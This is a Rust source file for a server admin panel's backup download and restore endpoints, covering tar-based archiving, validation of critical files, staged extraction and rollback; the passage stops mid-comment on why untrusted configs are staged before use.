use crate::server::statistics::{
    backup::{check_archive_root, MEMBER as STATS_MEMBER},
    Statistics,
};
use crate::server::web::auth::{self, AuthError};
use axum::body::{Body, Bytes};
use axum::http::{header, HeaderValue, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::Json;
use serde_json::json;
use std::path::{Component, Path};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

#[path = "backup/hook_paths.rs"]
mod hook_paths;

const MANAGED_BACKUP_ROOT: &str = "/etc/qeli";
const ARCHIVE_BUDGET: Duration = Duration::from_secs(60);
// Match the upload body limit: never return a portable backup the panel cannot upload.
const PORTABLE_ARCHIVE_LIMIT: usize = super::MAX_BODY_BYTES;
const SNAPSHOT_LIMIT: usize = 64 * 1024 * 1024;
const ARCHIVE_TEXT_LIMIT: usize = 16 * 1024 * 1024;

fn tar_command() -> std::process::Command {
    let mut command = std::process::Command::new("tar");
    // Validation, extraction and snapshots must interpret the same explicit options.
    command
        .env("LC_ALL", "C")
        .env_remove("TAR_OPTIONS")
        .env_remove("GZIP");
    command
}

fn archive_budget(until: Instant) -> Result<(), String> {
    if Instant::now() >= until {
        Err(
            "archive operation timed out before publication; retry after checking server resources"
                .into(),
        )
    } else {
        Ok(())
    }
}

async fn archive_lock(
    state: &std::sync::Arc<crate::server::ServerState>,
    until: Instant,
) -> Result<tokio::sync::OwnedMutexGuard<()>, &'static str> {
    let guard = tokio::time::timeout_at(
        tokio::time::Instant::from_std(until),
        state.config_write_lock.clone().lock_owned(),
    )
    .await
    .map_err(|_| "config is busy; archive operation timed out")?;
    if Instant::now() >= until {
        return Err("config is busy; archive operation timed out");
    }
    Ok(guard)
}
const TRANSIENT_TAR_EXCLUDES: &[&str] = &[
    // Advisory lock inodes are local coordination state, never archive data.
    "qeli/*.lock",
    "qeli/.pre-restore-*.tgz",
    "qeli/.restore-upload-*.tgz",
    "qeli/.restore-staging-*",
];
const PORTABLE_TAR_EXCLUDES: &[&str] = &[
    "qeli/.config-history",
    // The legacy key can remain after migration to /var/lib/qeli. Never export it beside the
    // encrypted password values: the portable archive deliberately excludes encryption keys.
    "qeli/panel-secret.key",
    "qeli/notify.json",
];

fn append_tar_excludes(command: &mut std::process::Command, portable: bool) {
    for pattern in TRANSIENT_TAR_EXCLUDES {
        command.arg(format!("--exclude={pattern}"));
    }
    if portable {
        for pattern in PORTABLE_TAR_EXCLUDES {
            command.arg(format!("--exclude={pattern}"));
        }
    }
}

fn archive_command(portable: bool) -> std::process::Command {
    let mut command = tar_command();
    command.args(["czf", "-", "--xattrs"]);
    // Portable downloads verify required members separately. A rollback snapshot
    // must be complete: even an optional unreadable file makes restoration unsafe.
    if portable {
        command.arg("--ignore-failed-read");
    }
    append_tar_excludes(&mut command, portable);
    command
}

fn create_archive_command(parent: &Path, portable: bool) -> std::process::Command {
    let mut command = archive_command(portable);
    command.arg("-C").arg(parent).arg("qeli");
    command
}

struct BackupScratch(std::path::PathBuf);

impl BackupScratch {
    fn new() -> std::io::Result<Self> {
        use std::os::unix::fs::DirBuilderExt;

        let path = std::env::temp_dir().join(format!(
            "qeli-backup-{}-{:016x}",
            std::process::id(),
            rand::random::<u64>()
        ));
        std::fs::DirBuilder::new().mode(0o700).create(&path)?;
        Ok(Self(path))
    }
}

impl Drop for BackupScratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn file_is_missing(path: impl AsRef<Path>) -> bool {
    std::fs::symlink_metadata(path).is_err_and(|error| error.kind() == std::io::ErrorKind::NotFound)
}

fn portable_archive_command(
    hooks: &hook_paths::HookFiles,
    empty_users: Option<&str>,
) -> anyhow::Result<(std::process::Command, Option<BackupScratch>)> {
    let mut command = archive_command(true);
    command.args(["--no-wildcards", "--anchored"]);
    // Hook protection is at the top-level subtree boundary, just as on restore.
    for entry in std::fs::read_dir(MANAGED_BACKUP_ROOT)? {
        let entry = entry?;
        let name = entry.file_name();
        if hooks.contains(&name.to_string_lossy()) {
            let mut exclusion = std::ffi::OsString::from("--exclude=qeli/");
            exclusion.push(name);
            command.arg(exclusion);
        }
    }
    command.args(["-C", "/etc", "qeli"]);
    // Represent a genuinely inline-only ACL with an empty external database in the
    // archive. Older archives missing a required users file still fail on restore.
    let scratch = if let Some(member) = empty_users {
        let scratch = BackupScratch::new()?;
        let path = scratch.0.join(member);
        std::fs::create_dir_all(path.parent().expect("managed archive member has a parent"))?;
        crate::util::write_atomic_private(&path, b"")?;
        command.arg("-C").arg(&scratch.0).arg(member);
        Some(scratch)
    } else {
        None
    };
    Ok((command, scratch))
}

fn validate_critical_sources(paths: &[CriticalBackupPath]) -> Result<(), String> {
    for item in paths {
        let path = Path::new("/etc").join(&item.archive_path);
        let metadata = std::fs::symlink_metadata(&path).map_err(|error| {
            format!(
                "backup aborted: '{}' is unavailable ({}) — {error}",
                path.display(),
                item.reason
            )
        })?;
        if !metadata.file_type().is_file() {
            return Err(format!(
                "backup aborted: '{}' is not a regular file ({})",
                path.display(),
                item.reason
            ));
        }
        std::fs::File::open(&path).map_err(|error| {
            format!(
                "backup aborted: '{}' is unreadable ({}) — {error}",
                path.display(),
                item.reason
            )
        })?;
    }
    Ok(())
}

fn inspect_backup_archive(
    bytes: Vec<u8>,
    until: Instant,
) -> Result<(Vec<u8>, std::collections::HashSet<String>), String> {
    let members = listing::generated_members(&bytes, until)?;
    Ok((bytes, members))
}

#[cfg(test)]
fn read_backup_member(
    bytes: Vec<u8>,
    member: &str,
    until: Instant,
) -> Result<(Vec<u8>, String), String> {
    let mut command = tar_command();
    command.args(["xOzf", "-", "--", member]);
    let output = crate::system_command::Command::from(command)
        .output_bounded(until, ARCHIVE_TEXT_LIMIT, Some(&bytes))
        .map_err(|error| format!("cannot read archived configuration: {error}"))?;
    if !output.status.success() {
        return Err(format!(
            "cannot read archived configuration: {}",
            String::from_utf8_lossy(&output.stderr)
        ));
    }
    let raw = String::from_utf8(output.stdout)
        .map_err(|error| format!("archived configuration is not UTF-8: {error}"))?;
    Ok((bytes, raw))
}

fn extract_archive(
    source: &str,
    destination: &Path,
    until: Instant,
    input: Option<&[u8]>,
) -> Result<(), String> {
    let mut command = tar_command();
    command
        .args(["xzf", source, "--no-same-owner", "--xattrs", "-C"])
        .arg(destination);
    let output = crate::system_command::Command::from(command)
        .output_bounded(until, ARCHIVE_TEXT_LIMIT, input)
        .map_err(|error| format!("tar extract execution failed: {error}"))?;
    if !output.status.success() {
        return Err(format!(
            "extract failed: {}",
            String::from_utf8_lossy(&output.stderr)
        ));
    }
    Ok(())
}

#[derive(Debug)]
struct CriticalBackupPath {
    archive_path: String,
    reason: &'static str,
}

/// Map an active configuration path to the member name used by the portable panel archive.
/// The panel archive deliberately has one managed root. Silently accepting a path outside
/// that root is worse than refusing the operation: the resulting archive looks complete but
/// cannot reproduce the running server.
fn managed_archive_path(path: &str, label: &str) -> Result<String, String> {
    let path = Path::new(path);
    if !path.is_absolute() {
        return Err(format!(
            "panel backup unavailable: active {label} path '{}' is relative; move it below {MANAGED_BACKUP_ROOT} or take a manual backup",
            path.display()
        ));
    }
    let relative = path.strip_prefix(MANAGED_BACKUP_ROOT).map_err(|_| {
        format!(
            "panel backup unavailable: active {label} path '{}' is outside {MANAGED_BACKUP_ROOT}; the panel will not claim that a partial archive is complete. Move it below {MANAGED_BACKUP_ROOT} or take a manual backup that includes the external path",
            path.display()
        )
    })?;
    if relative.as_os_str().is_empty()
        || !relative
            .components()
            .all(|component| matches!(component, Component::Normal(_)))
    {
        return Err(format!(
            "panel backup unavailable: active {label} path '{}' is not a normal file below {MANAGED_BACKUP_ROOT}",
            path.display()
        ));
    }
    Ok(format!(
        "qeli/{}",
        relative.to_string_lossy().replace('\\', "/")
    ))
}

fn critical_backup_paths(
    config: &crate::config::server::ServerConfig,
    config_path: &str,
) -> Result<Vec<CriticalBackupPath>, String> {
    let mut paths = vec![CriticalBackupPath {
        archive_path: managed_archive_path(config_path, "server config")?,
        reason: "the active server configuration",
    }];
    paths.push(CriticalBackupPath {
        archive_path: managed_archive_path(&config.auth.users_file, "users database")?,
        reason: "the active users database",
    });
    for profile in &config.profiles {
        let identity_path = crate::server::profile_identity_path(profile);
        if !profile.enabled && file_is_missing(&identity_path) {
            continue;
        }
        paths.push(CriticalBackupPath {
            archive_path: managed_archive_path(
                &identity_path,
                &format!("identity key for profile '{}'", profile.name),
            )?,
            reason: "a server identity key; restoring without it would break pinned clients",
        });
    }
    if config.web.enabled && config.web.tls {
        for (path, label) in [
            (
                if config.web.tls_cert.is_empty() {
                    "/etc/qeli/web-tls-cert.pem"
                } else {
                    &config.web.tls_cert
                },
                "panel TLS certificate",
            ),
            (
                if config.web.tls_key.is_empty() {
                    "/etc/qeli/web-tls-key.pem"
                } else {
                    &config.web.tls_key
                },
                "panel TLS private key",
            ),
        ] {
            paths.push(CriticalBackupPath {
                archive_path: managed_archive_path(path, label)?,
                reason: "the active panel TLS material",
            });
        }
    }
    paths.sort_by(|a, b| a.archive_path.cmp(&b.archive_path));
    Ok(paths)
}

#[derive(Debug)]
struct BackupPlan {
    raw: String,
    config_member: String,
    critical_paths: Vec<CriticalBackupPath>,
    empty_users: Option<String>,
}

// File reads/stat/open and parsing run while the worker retains the config write lease.
fn backup_preflight(config_path: &str, until: Instant) -> Result<BackupPlan, (StatusCode, String)> {
    let internal = |error: String| (StatusCode::INTERNAL_SERVER_ERROR, error);
    let conflict = |error: String| (StatusCode::CONFLICT, error);
    archive_budget(until).map_err(internal)?;
    // The shared loader refuses special files without waiting on FIFO open and
    // verifies one stable inode snapshot and enforces the worker's INI size limit.
    let (current_raw, _) = crate::config_source::load(config_path)
        .map_err(|error| internal(error.to_string()))?
        .into_parts();
    archive_budget(until).map_err(internal)?;
    let config = crate::config::parse_server_config(&current_raw)
        .map_err(|error| conflict(error.to_string()))?;
    let mut critical_paths = critical_backup_paths(&config, config_path).map_err(conflict)?;
    let usage_path =
        crate::server::usage::runtime_path().map_err(|error| conflict(error.to_string()))?;
    if !file_is_missing(&usage_path) {
        critical_paths.push(CriticalBackupPath {
            archive_path: managed_archive_path(&usage_path, "usage counters").map_err(conflict)?,
            reason: "active usage counters required to retain download quotas",
        });
    }
    let users_path =
        managed_archive_path(&config.auth.users_file, "users database").map_err(conflict)?;
    // Both an empty first-run database and inline-only accounts can start
    // without an external file. Include an empty external INI for restore.
    let empty_users = file_is_missing(&config.auth.users_file).then_some(users_path);
    for item in &critical_paths {
        if empty_users.as_deref() != Some(&item.archive_path)
            || item.reason != "the active users database"
        {
            validate_critical_sources(std::slice::from_ref(item)).map_err(internal)?;
        }
    }
    let config_member = managed_archive_path(config_path, "server config").map_err(conflict)?;
    archive_budget(until).map_err(internal)?;
    Ok(BackupPlan {
        raw: current_raw,
        config_member,
        critical_paths,
        empty_users,
    })
}

/// Stream a gzip tarball of `/etc/qeli` (config + users file + identity keys) for
/// off-box backup. Use the panel restore endpoint to validate and publish it.
#[derive(Default, serde::Deserialize)]
pub struct BackupQuery {
    #[serde(default, deserialize_with = "de_flexible_bool")]
    pub statistics: Option<bool>,
}

pub async fn download_backup(
    axum::extract::State(state): axum::extract::State<std::sync::Arc<crate::server::ServerState>>,
    _guard: auth::AuthGuard,
    axum::extract::Query(q): axum::extract::Query<BackupQuery>,
) -> Result<Response, AuthError> {
    let until = Instant::now() + ARCHIVE_BUDGET;
    let write_guard = match archive_lock(&state, until).await {
        Ok(guard) => guard,
        Err(error) => return Ok((StatusCode::CONFLICT, error).into_response()),
    };
    let config_path = state
        .config_path
        .lock()
        .await
        .clone()
        .unwrap_or_else(|| "/etc/qeli/server.conf".to_string());
    let retained_hooks = state.retained_restore_hooks();
    let statistics = q
        .statistics
        .unwrap_or(false)
        .then(|| state.metrics.statistics.clone());
    let out = crate::config_transaction::blocking(write_guard, move || {
        build_portable_backup(&config_path, &retained_hooks, until, statistics.as_deref())
    })
    .await;
    let (bytes, warning) = match out {
        Ok((_, Ok(archive))) => archive,
        Ok((_, Err((status, error)))) => return Ok((status, error).into_response()),
        Err(error) => {
            return Ok((
                StatusCode::INTERNAL_SERVER_ERROR,
                format!("backup task failed: {error}"),
            )
                .into_response())
        }
    };

    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let fname = format!("qeli-backup-{ts}.tar.gz");
    let mut resp = Response::new(Body::from(bytes));
    let h = resp.headers_mut();
    h.insert(
        header::CONTENT_TYPE,
        HeaderValue::from_static("application/gzip"),
    );
    if let Ok(v) = HeaderValue::from_str(&format!("attachment; filename=\"{fname}\"")) {
        h.insert(header::CONTENT_DISPOSITION, v);
    }
    if warning {
        h.insert("x-qeli-backup-warning", HeaderValue::from_static("1"));
    }
    Ok(resp)
}

fn build_portable_backup(
    config_path: &str,
    retained_hooks: &[String],
    until: Instant,
    statistics: Option<&Statistics>,
) -> Result<(Vec<u8>, bool), (StatusCode, String)> {
    let internal = |error: String| (StatusCode::INTERNAL_SERVER_ERROR, error);
    let incompatible = |error: String| (StatusCode::CONFLICT, error);
    check_archive_root(Path::new(MANAGED_BACKUP_ROOT)).map_err(|e| incompatible(e.to_string()))?;
    let plan = backup_preflight(config_path, until)?;
    let hooks = hook_referenced_files(config_path, retained_hooks);
    for item in &plan.critical_paths {
        if item
            .archive_path
            .strip_prefix("qeli/")
            .and_then(|path| path.split('/').next())
            .is_some_and(|name| hooks.contains(name))
        {
            return Err(incompatible(format!(
                "panel backup unavailable: '{}' shares a directory or name protected by a routing hook; use a manual backup",
                item.archive_path
            )));
        }
    }
    let (mut command, _scratch) = portable_archive_command(&hooks, plan.empty_users.as_deref())
        .map_err(|error| internal(format!("cannot prepare portable backup: {error}")))?;
    let _statistics = statistics
        .map(|stats| {
            let scratch = BackupScratch::new().map_err(|error| internal(error.to_string()))?;
            if !append_statistics(&mut command, stats, &scratch)
                .map_err(|error| incompatible(format!("Cannot include statistics: {error}")))?
            {
                return Err(incompatible("Statistics database does not exist".into()));
            }
            Ok(scratch)
        })
        .transpose()?;
    let output = crate::system_command::Command::from(command)
        .output_bounded(until, PORTABLE_ARCHIVE_LIMIT, None)
        .map_err(|error| internal(format!("tar execution failed: {error}")))?;
    let tar_error = String::from_utf8_lossy(&output.stderr);
    let warning = !output.status.success() || !tar_error.trim().is_empty();
    if !output.stdout.starts_with(&[0x1f, 0x8b]) {
        return Err(internal(format!("tar failed: {}", tar_error.trim())));
    }

    let (bytes, members) = inspect_backup_archive(output.stdout, until)
        .map_err(|error| incompatible(format!("backup cannot be restored: {error}")))?;
    if members.contains(STATS_MEMBER) != statistics.is_some() {
        return Err(incompatible("Backup statistics member mismatch".into()));
    }
    if let Some(member) = plan.empty_users.as_ref() {
        if !file_is_missing(Path::new("/etc").join(member)) {
            return Err(incompatible(
                "users database appeared while creating backup; retry the download".into(),
            ));
        }
    }
    if let Some(item) = plan
        .critical_paths
        .iter()
        .find(|item| !members.contains(&item.archive_path))
    {
        return Err(internal(format!(
            "backup aborted: '{}' is MISSING from the generated archive ({}). tar: {}",
            item.archive_path,
            item.reason,
            tar_error.trim()
        )));
    }
    let scratch = BackupScratch::new().map_err(|error| internal(error.to_string()))?;
    extract_archive("-", &scratch.0, until, Some(&bytes)).map_err(incompatible)?;
    if let Some(stats) = statistics {
        stats
            .validate_snapshot(&scratch.0.join(STATS_MEMBER))
            .map_err(|error| incompatible(format!("Cannot verify statistics: {error}")))?;
    }
    let archived_raw = crate::server::read_config_text(scratch.0.join(&plan.config_member))
        .map_err(|error| incompatible(format!("cannot read archived configuration: {error}")))?;
    if archived_raw != plan.raw {
        return Err(incompatible(
            "server config changed while creating backup; retry the download".into(),
        ));
    }
    vet_staged_tree_with_hooks(
        &scratch.0.join("qeli").to_string_lossy(),
        config_path,
        retained_hooks,
    )
    .map_err(|error| incompatible(format!("backup cannot be restored: {error}")))?;
    archive_budget(until).map_err(internal)?;
    if warning {
        log::warn!(
            "Portable backup passed critical-file validation but tar reported warnings: {}",
            tar_error.trim().chars().take(2048).collect::<String>()
        );
    }
    Ok((bytes, warning))
}

/// Query string for `POST /api/restore`. (Р1)
#[derive(Default, serde::Deserialize)]
pub struct RestoreQuery {
    /// `true`/`1` → exact restore: managed files absent from the archive
    /// are DELETED, so the result matches the backup rather than being a union with it.
    /// Absent/false → overlay (the historical, non-destructive behaviour).
    #[serde(default, deserialize_with = "de_flexible_bool")]
    pub exact: Option<bool>,
    #[serde(default, deserialize_with = "de_flexible_bool")]
    pub statistics: Option<bool>,
    #[serde(default, deserialize_with = "de_flexible_bool")]
    pub inspect: Option<bool>,
}

/// Accept `1/0`, `true/false`, `yes/no` — a query param arrives as a string, and
/// `?exact=1` is what a curl user will type.
fn de_flexible_bool<'de, D>(d: D) -> Result<Option<bool>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    use serde::Deserialize as _;
    let s = Option::<String>::deserialize(d)?;
    s.map(|v| match v.trim().to_ascii_lowercase().as_str() {
        "1" | "true" | "yes" | "on" => Ok(true),
        "0" | "false" | "no" | "off" => Ok(false),
        _ => Err(serde::de::Error::custom(
            "expected true/false, 1/0, yes/no or on/off",
        )),
    })
    .transpose()
}

/// Sentinel for "a restore is already running" so the handler can answer 409 without
/// re-deriving it from prose. (S-08)
const RESTORE_BUSY: &str = "another restore is already in progress — retry once it finishes";

/// Failures that are the SERVER's fault (it could not run tar, create the staging dir,
/// or publish) rather than the uploaded archive's. Everything else a restore rejects is
/// a property of the upload — bad gzip, traversal, empty, refused content — and is a
/// 400. Listed in one place instead of threading a status through ~15 return sites; the
/// strings are ours and live next to the code that emits them. (S-13)
const SERVER_FAULT_MARKERS: &[&str] = &[
    "archive operation timed out",
    "write temp file",
    "tar list failed",
    "tar extract execution failed",
    "extract failed:",
    "cannot lock runtime dependency for restore",
    "cannot plan exact cleanup",
    "cannot lock server config for restore",
    "cannot create the staging directory",
    "publishing the restored files failed",
    "could not run tar for the pre-restore snapshot",
    "could not take the pre-restore snapshot",
    "staged tree unreadable",
    "cannot inspect staged entry",
    "cannot normalize restored config/key permissions",
];

fn restore_lock_error(prefix: &str, error: anyhow::Error) -> String {
    // FileLock distinguishes bounded flock contention from open/stat/trust/I/O errors.
    // Match its error prefix, never arbitrary text from a configured pathname.
    let detail = error.to_string();
    if detail.starts_with("timed out waiting for lock ") {
        format!("restore lock contention: {prefix}: {detail}")
    } else {
        format!("{prefix}: {detail}")
    }
}

fn restore_error_status(msg: &str) -> StatusCode {
    if msg == RESTORE_BUSY || msg.starts_with("restore lock contention:") {
        StatusCode::CONFLICT
    } else if SERVER_FAULT_MARKERS.iter().any(|m| msg.contains(m)) {
        StatusCode::INTERNAL_SERVER_ERROR
    } else {
        StatusCode::BAD_REQUEST
    }
}

/// Keep SQLite outside the configuration tree, including in rollback archives.
fn append_statistics(
    command: &mut std::process::Command,
    stats: &Statistics,
    scratch: &BackupScratch,
) -> anyhow::Result<bool> {
    let exists = stats.snapshot_to(&scratch.0.join(STATS_MEMBER), listing::MAX_BYTES)?;
    if exists {
        command.arg("-C").arg(&scratch.0).arg(STATS_MEMBER);
    }
    Ok(exists)
}

fn inspect_upload(data: &[u8], until: Instant) -> Result<bool, String> {
    let scratch = BackupScratch::new().map_err(|e| e.to_string())?;
    let archive = scratch.0.join("upload.tgz");
    crate::util::write_atomic_private(&archive, data).map_err(|e| e.to_string())?;
    listing::validate_archive(&archive.to_string_lossy(), until).map(|(_, present)| present)
}

/// Inspect without publishing, or restore the managed qeli/ tree with an
/// optional, independently selected statistics snapshot.
pub async fn restore_backup(
    axum::extract::State(state): axum::extract::State<std::sync::Arc<crate::server::ServerState>>,
    _guard: auth::AuthGuard,
    axum::extract::Query(q): axum::extract::Query<RestoreQuery>,
    body: Bytes,
) -> Result<Response, AuthError> {
    // Reserve before waiting for a config writer: a second restore must not queue
    // behind the first and unexpectedly overwrite its result afterwards.
    let restore_guard = match RESTORE_LOCK.try_lock() {
        Ok(guard) => guard,
        Err(_) => {
            return Ok((
                StatusCode::CONFLICT,
                Json(json!({"ok": false, "error": RESTORE_BUSY})),
            )
                .into_response())
        }
    };
    let until = Instant::now() + ARCHIVE_BUDGET;
    if q.inspect.unwrap_or(false) {
        let result = tokio::task::spawn_blocking(move || {
            let _guard = restore_guard;
            inspect_upload(&body, until)
        })
        .await;
        return Ok(match result {
            Ok(Ok(present)) => Json(json!({"ok":true,"has_statistics":present})).into_response(),
            Ok(Err(error)) => (
                StatusCode::BAD_REQUEST,
                Json(json!({"ok":false,"error":error})),
            )
                .into_response(),
            Err(error) => (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(json!({"ok":false,"error":error.to_string()})),
            )
                .into_response(),
        });
    }
    let write_guard = match archive_lock(&state, until).await {
        Ok(guard) => guard,
        Err(error) => return Ok((StatusCode::CONFLICT, error).into_response()),
    };
    let config_path = state
        .config_path
        .lock()
        .await
        .clone()
        .unwrap_or_else(|| "/etc/qeli/server.conf".to_string());
    // Restore must also repair a corrupt live config. Validate the destination here;
    // the uploaded config and its dependencies are validated in staging before publish.
    if let Err(error) = managed_archive_path(&config_path, "server config") {
        return Ok((
            StatusCode::CONFLICT,
            Json(json!({
                "ok": false,
                "error": format!("restore unavailable: {error}")
            })),
        )
            .into_response());
    }
    // A restore replaces the same files as Configuration/Quick Start. Keep it mutually
    // exclusive with those read-modify-write operations so neither can publish a stale tree
    // over the other while extraction and validation are in progress.
    // `?exact=1` opts into deleting live files the archive does not contain. Default stays
    // OVERLAY: exact restore removes data, and that must never be what a plain "Restore"
    // click does. (Р1)
    let exact = q.exact.unwrap_or(false);
    let statistics = q
        .statistics
        .unwrap_or(false)
        .then(|| state.metrics.statistics.clone());
    let retained_hooks = state.retained_restore_hooks();
    let result = crate::config_transaction::blocking(write_guard, move || {
        let _restore_guard = restore_guard;
        restore_blocking(
            &body,
            exact,
            &config_path,
            until,
            &retained_hooks,
            statistics.as_deref(),
        )
    })
    .await;
    // A failed restore used to answer 200 {ok:false}: the panel rendered the error, but
    // every non-browser caller (curl, a deploy script, uptime monitoring) read "success".
    // The body shape is unchanged — the panel's apiFetch parses JSON on any status. (S-13)
    let (status, payload) = match result {
        Ok((_, Ok(result))) => {
            // Notify (Tier-3): a successful restore changed /etc/qeli on disk.
            crate::server::notify::fire(
                crate::server::notify::Event::Restore,
                "config restored from an uploaded backup",
            );
            (
                StatusCode::OK,
                json!({ "ok": true, "message": result.message,
                "restart_required": true, "rollback_snapshot": result.rollback_snapshot,
                "statistics_restored": q.statistics.unwrap_or(false) }),
            )
        }
        Ok((_, Err(e))) => (
            restore_error_status(&e.error),
            json!({
                "ok": false, "error": e.error, "publication_started": e.publication_started,
                "rollback_snapshot": e.rollback_snapshot
            }),
        ),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            json!({ "ok": false, "error": format!("task error: {e}") }),
        ),
    };
    Ok((status, Json(payload)).into_response())
}

/// The blocking worker holds admission through publication even if the request is cancelled.
static RESTORE_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());
static RESTORE_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

/// Plan exact cleanup before publication empties the staging tree. Operational
/// files and subtrees used by retained hooks are local to the destination.
fn plan_exact_prune(
    staged: &Path,
    live: &Path,
    hooks: &hook_paths::HookFiles,
    until: Instant,
) -> Result<Vec<(std::path::PathBuf, bool)>, String> {
    let mut archived =
        std::fs::read_dir(staged).map_err(|error| format!("staged tree unreadable: {error}"))?;
    if archived
        .next()
        .transpose()
        .map_err(|error| format!("staged tree unreadable: {error}"))?
        .is_none()
    {
        return Err("refusing to prune: the archive's file list is empty".into());
    }
    let mut plan = Vec::new();
    collect_exact_prune(Some(staged), live, Some(hooks), &mut plan, until)
        .map_err(|error| format!("cannot plan exact cleanup: {error}"))?;
    Ok(plan)
}

fn collect_exact_prune(
    staged: Option<&Path>,
    live: &Path,
    hooks: Option<&hook_paths::HookFiles>,
    plan: &mut Vec<(std::path::PathBuf, bool)>,
    until: Instant,
) -> std::io::Result<()> {
    for entry in std::fs::read_dir(live)? {
        crate::operation_budget::check_until(until)?;
        let entry = entry?;
        let name = entry.file_name();
        let label = name.to_string_lossy();
        if label.starts_with('.')
            || label.ends_with(".lock")
            || hooks.is_some_and(|hooks| hooks.contains(&label))
        {
            continue;
        }
        let staged_entry = if let Some(dir) = staged {
            let path = dir.join(&name);
            match std::fs::symlink_metadata(&path) {
                Ok(_) => Some(path),
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => None,
                Err(error) => return Err(error),
            }
        } else {
            None
        };
        let live_entry = entry.path();
        let is_dir = entry.file_type()?.is_dir();
        if is_dir {
            collect_exact_prune(staged_entry.as_deref(), &live_entry, None, plan, until)?;
        }
        if staged_entry.is_none() {
            plan.push((live_entry, is_dir));
        }
    }
    Ok(())
}

fn prune_absent(plan: Vec<(std::path::PathBuf, bool)>) -> (usize, Vec<String>) {
    let mut removed = 0;
    let mut errors = Vec::new();
    for (path, is_dir) in plan {
        let result = if is_dir {
            std::fs::remove_dir(&path)
        } else {
            std::fs::remove_file(&path)
        };
        match result {
            Ok(()) => removed += 1,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) if is_dir && error.kind() == std::io::ErrorKind::DirectoryNotEmpty => {}
            Err(error) => errors.push(format!("{}: {error}", path.display())),
        }
    }
    (removed, errors)
}

#[path = "backup_listing.rs"]
mod listing;

#[derive(Debug)]
struct RestoreFailure {
    error: String,
    publication_started: bool,
    rollback_snapshot: Option<String>,
}
impl From<String> for RestoreFailure {
    fn from(error: String) -> Self {
        Self {
            error,
            publication_started: false,
            rollback_snapshot: None,
        }
    }
}
impl From<&str> for RestoreFailure {
    fn from(error: &str) -> Self {
        error.to_owned().into()
    }
}

fn lock_restore_dependencies(
    root: &Path,
    config_path: &str,
    until: Instant,
) -> Result<Vec<crate::util::FileLock>, String> {
    let mut paths = std::collections::BTreeSet::new();
    let relative = qeli_relative_path(config_path).ok_or("invalid active config path")?;
    let staged = crate::server::read_config_text(root.join(relative)).map_err(|e| e.to_string())?;
    let candidate = crate::config::parse_server_config(&staged).map_err(|e| e.to_string())?;
    let current = crate::server::read_config_text(config_path)
        .ok()
        .and_then(|raw| crate::config::parse_server_config(&raw).ok());
    for config in std::iter::once(&candidate).chain(current.as_ref()) {
        paths.insert(config.auth.users_file.clone());
        for profile in &config.profiles {
            paths.insert(crate::server::profile_identity_path(profile));
        }
    }
    let active = std::fs::canonicalize(config_path).unwrap_or_else(|_| config_path.into());
    let mut guards = Vec::new();
    let mut locked = std::collections::BTreeSet::new();
    for path in paths {
        // External dependencies are inspected, but restore cannot publish/prune them.
        if qeli_relative_path(&path).is_none() {
            continue;
        }
        let target = std::fs::canonicalize(&path).unwrap_or_else(|_| path.into());
        if target == active || !locked.insert(target.clone()) {
            continue;
        } // already held by restore_blocking
        if let Some(parent) = target.parent() {
            use std::os::unix::fs::DirBuilderExt;
            std::fs::DirBuilder::new()
                .recursive(true)
                .mode(0o700)
                .create(parent)
                .map_err(|error| {
                    format!(
                        "cannot lock runtime dependency for restore '{}': {error}",
                        target.display()
                    )
                })?;
        }
        let wait = until
            .saturating_duration_since(Instant::now())
            .min(Duration::from_secs(5));
        guards.push(
            crate::util::FileLock::acquire_timeout(&target, wait).map_err(|error| {
                restore_lock_error(
                    &format!(
                        "cannot lock runtime dependency for restore '{}'",
                        target.display()
                    ),
                    error,
                )
            })?,
        );
    }
    Ok(guards)
}

#[derive(Debug)]
struct RestoreSuccess {
    message: String,
    rollback_snapshot: String,
}

fn restore_blocking(
    data: &[u8],
    exact: bool,
    config_path: &str,
    until: Instant,
    retained_hooks: &[String],
    statistics: Option<&Statistics>,
) -> Result<RestoreSuccess, RestoreFailure> {
    archive_budget(until)?;
    check_archive_root(Path::new(MANAGED_BACKUP_ROOT)).map_err(|e| e.to_string())?;
    if data.len() < 3 || data[0] != 0x1f || data[1] != 0x8b {
        return Err("not a gzip archive".into());
    }
    // Share the INI sidecar with panel saves and set-web-password for the
    // entire staging and publication transaction. The restore already runs on
    // a blocking worker; waiting here does not stall the async executor.
    let lock_path = std::fs::canonicalize(config_path)
        .unwrap_or_else(|_| std::path::PathBuf::from(config_path));
    let lock_wait = until
        .saturating_duration_since(Instant::now())
        .min(Duration::from_secs(5));
    let _config_file_guard = crate::util::FileLock::acquire_timeout(&lock_path, lock_wait)
        .map_err(|error| restore_lock_error("cannot lock server config for restore", error))?;
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    // Unique per restore: seconds + pid + an in-process counter. Every temporary path
    // below (upload, snapshot, staging dir) is derived from this. (S-08)
    let uniq = format!(
        "{ts}-{}-{}",
        std::process::id(),
        RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
    );
    let tmp = &format!("/etc/qeli/.restore-upload-{uniq}.tgz");
    // Born 0600: the uploaded archive contains identity keys + user hashes, so it
    // must not be world-readable in the write window or after a crash.
    crate::util::write_atomic_private(tmp, data).map_err(|e| format!("write temp file: {e}"))?;
    let cleanup = || {
        let _ = std::fs::remove_file(tmp);
    };

    // The listing is consumed with bounded memory, entry/expanded-byte budgets and
    // a deadline. Stop tar (and gzip) before a hostile archive can grow its output.
    let (count, has_statistics) = match listing::validate_archive(tmp, until) {
        Ok(count) => count,
        Err(error) => {
            cleanup();
            return Err(error.into());
        }
    };

    // Extract into a STAGING directory, never straight into /etc/qeli. The checks above
    // are structural (paths, links, bomb) and say nothing about CONTENT — and content is
    // the dangerous part: `routing.post_up` is run through `/bin/sh -c` at profile start
    // (see hooks.rs), so extracting an attacker's config in place turned an authenticated
